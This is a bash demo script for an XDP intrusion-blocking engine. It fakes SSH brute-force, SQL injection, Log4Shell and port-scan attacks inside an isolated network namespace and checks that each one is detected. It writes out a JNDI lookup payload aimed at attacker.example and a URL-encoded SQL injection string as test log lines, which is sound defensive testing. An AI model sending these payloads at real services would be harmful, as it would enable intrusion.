#!/bin/bash
# SPDX-License-Identifier: MIT
#
# The whole stack on a throwaway virtual network: local-api, bouncer-xdp
# and the engine, then five attacks from a network namespace, and the
# dashboard to watch them in. Nothing touches your real network
# interfaces, and the installed services (if any) keep running: the demo
# has its own BPF pin folder (a private mount of /sys/fs/bpf), its own
# control socket, database and port.
#
#   make && sudo make demo     start, attack, wait for Enter, remove everything
#   sudo make demo-stop        remove a demo whose terminal was closed
#
# DEMO_PORT (default 8089) is the dashboard's port. DEMO_CHECK=1 removes
# everything right after the results and fails if any attack was missed
# (CI runs it so).
set -euo pipefail
cd "$(dirname "$0")/.."

NS=xe-demo
HOST_IF=xe-demo-h
PEER_IF=xe-demo-p
HOST_IP=10.201.0.1
SSH_ATTACKER=10.201.0.2
SQLI_ATTACKER=10.201.0.3
LOG4J_ATTACKER=10.201.0.4
SCANNER=10.201.0.5
CLIENT=10.201.0.9
PORT=8099
DEMO_PORT=${DEMO_PORT:-8089}
STATE=/run/xdp-engine-demo.path
PROBE=(python3 tests/integration/net_probe.py)

die() { echo "demo: $*" >&2; exit 1; }

stop() {
    local work=""
    [[ -r $STATE ]] && work=$(cat "$STATE")
    if [[ -n $work && -r $work/pids ]]; then
        while read -r pid; do kill "$pid" 2>/dev/null || true; done <"$work/pids"
        sleep 1
    fi
    ip link del "$HOST_IF" 2>/dev/null || true
    ip netns del "$NS" 2>/dev/null || true
    if [[ -n $work && $work == /tmp/xdp-engine-demo.* ]]; then rm -rf "$work"; fi
    rm -f "$STATE"
}

[[ $EUID -eq 0 ]] || die "run as root: sudo make demo"

case "${1:-start}" in
    stop)
        stop
        echo "demo removed"
        exit 0
        ;;
    start)
        for f in engine engine-cli local-api bouncer-xdp xdp_prog.bpf.o; do
            [[ -e build/$f ]] || die "build/$f is missing: run make first (as yourself, not root)"
        done
        if [[ -e $STATE ]]; then
            # Left behind by a demo that was killed? Then clear it and go on.
            work=$(cat "$STATE")
            alive=no
            if [[ -r $work/pids ]]; then
                while read -r pid; do kill -0 "$pid" 2>/dev/null && alive=yes; done <"$work/pids"
            fi
            [[ $alive == no ]] || die "a demo is already running (sudo make demo-stop removes it)"
            stop
        fi
        # The rest runs with its own /sys/fs/bpf, so its pins can't clash
        # with an installed bouncer-xdp. When it exits, that mount goes and
        # the XDP program with it.
        exec unshare --mount --propagation private "$0" inside
        ;;
    inside) ;;
    *) die "usage: $0 [start|stop]" ;;
esac

mount -t bpf bpf /sys/fs/bpf
WORK=$(mktemp -d /tmp/xdp-engine-demo.XXXXXX)
echo "$WORK" >"$STATE"
trap 'stop' EXIT
trap 'exit 130' INT TERM HUP
chmod 755 "$WORK"
mkdir "$WORK/state"
cp -r config "$WORK/config"
: >"$WORK/auth.log"
: >"$WORK/access.log"
TOKEN=$(head -c 18 /dev/urandom | base64 | tr -d '/+=')
export XDP_ENGINE_SOCKET=$WORK/engine.sock

started() { echo "$1" >>"$WORK/pids"; }
can_connect() { ip netns exec "$NS" "${PROBE[@]}" connect "$1" "$HOST_IP" "$PORT"; }
wait_for() {
    local tries=$(($1 * 4))
    shift
    for _ in $(seq "$tries"); do
        if "$@"; then return 0; fi
        sleep 0.25
    done
    return 1
}
has_alert() {
    python3 - "$WORK/engine.db" "$1" "$2" <<'EOF'
import sqlite3, sys
db = sqlite3.connect(f"file:{sys.argv[1]}?mode=ro", uri=True)
n = db.execute("SELECT COUNT(*) FROM alerts WHERE rule = ? AND src_ip = ?", (sys.argv[2], sys.argv[3])).fetchone()[0]
sys.exit(0 if n else 1)
EOF
}
web() {  # web IP "REQUEST" [USER-AGENT]
    printf '%s - - [%s] "%s HTTP/1.1" 200 512 "-" "%s"\n' "$1" "$(date '+%d/%b/%Y:%H:%M:%S %z')" "$2" \
        "${3:-Mozilla/5.0 (X11; Linux x86_64)}" >>"$WORK/access.log"
}

echo "Setting up a virtual network: $HOST_IF ($HOST_IP) <-> namespace $NS..."
ip netns add "$NS"
ip link add "$HOST_IF" type veth peer name "$PEER_IF"
ip link set "$PEER_IF" netns "$NS"
ip addr add "$HOST_IP/24" dev "$HOST_IF"
ip link set "$HOST_IF" up
ip netns exec "$NS" ip link set lo up
for a in "$SSH_ATTACKER" "$SQLI_ATTACKER" "$LOG4J_ATTACKER" "$SCANNER" "$CLIENT"; do
    ip netns exec "$NS" ip addr add "$a/24" dev "$PEER_IF"
done
ip netns exec "$NS" ip link set "$PEER_IF" up
"${PROBE[@]}" listen "$HOST_IP" "$PORT" >/dev/null 2>&1 &
started $!

echo "Starting local-api, bouncer-xdp and the engine..."
LOCAL_API_TOKEN=$TOKEN ./build/local-api "$WORK/engine.db" "$DEMO_PORT" >"$WORK/local-api.log" 2>&1 &
started $!
wait_for 10 curl -sf "http://127.0.0.1:$DEMO_PORT/healthz" -o /dev/null ||
    die "local-api did not start on port $DEMO_PORT (in use? try DEMO_PORT=8090 sudo -E make demo): $(tail -n 2 "$WORK/local-api.log")"
LOCAL_API_TOKEN=$TOKEN ./build/bouncer-xdp "$HOST_IF" --lapi-url "http://127.0.0.1:$DEMO_PORT" --poll-interval 1 \
    --state-entries 4096 >"$WORK/bouncer-xdp.log" 2>&1 &
started $!
wait_for 10 test -e /sys/fs/bpf/xdp_engine/link_xdp_firewall || die "bouncer-xdp did not attach: $(tail -n 3 "$WORK/bouncer-xdp.log")"
./build/engine "$HOST_IF" --enforce --auth-log "$WORK/auth.log" --access-log "$WORK/access.log" \
    --config-dir "$WORK/config" --db "$WORK/engine.db" --state-dir "$WORK/state" </dev/null >"$WORK/engine.log" 2>&1 &
started $!
wait_for 30 test -S "$XDP_ENGINE_SOCKET" || die "the engine did not start: $(tail -n 5 "$WORK/engine.log")"
sleep 1
wait_for 5 can_connect "$CLIENT" || die "the test client can't connect even before any attack"

echo
echo "Attacks:"
echo "  1. SSH password guessing from $SSH_ATTACKER"
for i in 1 2 3 4 5 6 7 8; do
    echo "$(date '+%b %d %H:%M:%S') demo sshd[4242]: Failed password for invalid user admin from $SSH_ATTACKER port 5100$i ssh2" >>"$WORK/auth.log"
done
echo "  2. SQL injection from $SQLI_ATTACKER"
web "$SQLI_ATTACKER" "GET /item?id=1%27%20OR%20%271%27%3D%271"
echo "  3. Log4Shell from $LOG4J_ATTACKER"
web "$LOG4J_ATTACKER" "GET /" '${jndi:ldap://attacker.example/a}'
echo "  4. a port scan from $SCANNER (40 ports)"
ip netns exec "$NS" "${PROBE[@]}" forged-syns "$SCANNER" "$HOST_IP" 40
echo "  5. a port scan with a forged source: $CLIENT, which never sent it"
ip netns exec "$NS" "${PROBE[@]}" forged-syns "$CLIENT" "$HOST_IP" 40
sleep 3

echo
echo "Results:"
misses=0
result() {
    if "${@:2}"; then echo "  ok    $1"; else echo "  MISS  $1"; misses=$((misses + 1)); fi
}
blocked() { ! can_connect "$1"; }
result "$SSH_ATTACKER blocked in the kernel (SSH_BRUTE_FORCE)" wait_for 10 blocked "$SSH_ATTACKER"
result "$SQLI_ATTACKER blocked (HTTP_SQLI)" wait_for 5 blocked "$SQLI_ATTACKER"
result "$LOG4J_ATTACKER blocked (HTTP_JNDI)" wait_for 5 blocked "$LOG4J_ATTACKER"
result "$SCANNER alerted, not blocked: a bare SYN's source can be forged (PORT_SCAN)" wait_for 5 has_alert PORT_SCAN "$SCANNER"
forged_ok() { has_alert PORT_SCAN "$CLIENT" && can_connect "$CLIENT"; }
result "$CLIENT alerted for the forged scan, and still connects" wait_for 5 forged_ok

if [[ ${DEMO_CHECK:-} == 1 ]]; then
    [[ $misses -eq 0 ]] || { echo "$misses attack(s) missed; logs:"; tail -n 20 "$WORK"/*.log; exit 1; }
    exit 0
fi

cat <<EOF

Dashboard: http://127.0.0.1:$DEMO_PORT/ui/
Token:     $TOKEN
Console:   sudo XDP_ENGINE_SOCKET=$XDP_ENGINE_SOCKET ./build/engine-cli list
Try more:  sudo ip netns exec $NS bash   (you are now the attacker's network)
Logs:      $WORK/*.log

EOF
if [[ -t 0 ]]; then
    read -r -p "Press Enter to stop the demo and remove everything. " _
else
    echo "Running until stopped (sudo make demo-stop)."
    while :; do
        sleep 3600 &
        wait $! || break  # a signal interrupts the wait, and the trap removes everything
    done
fi
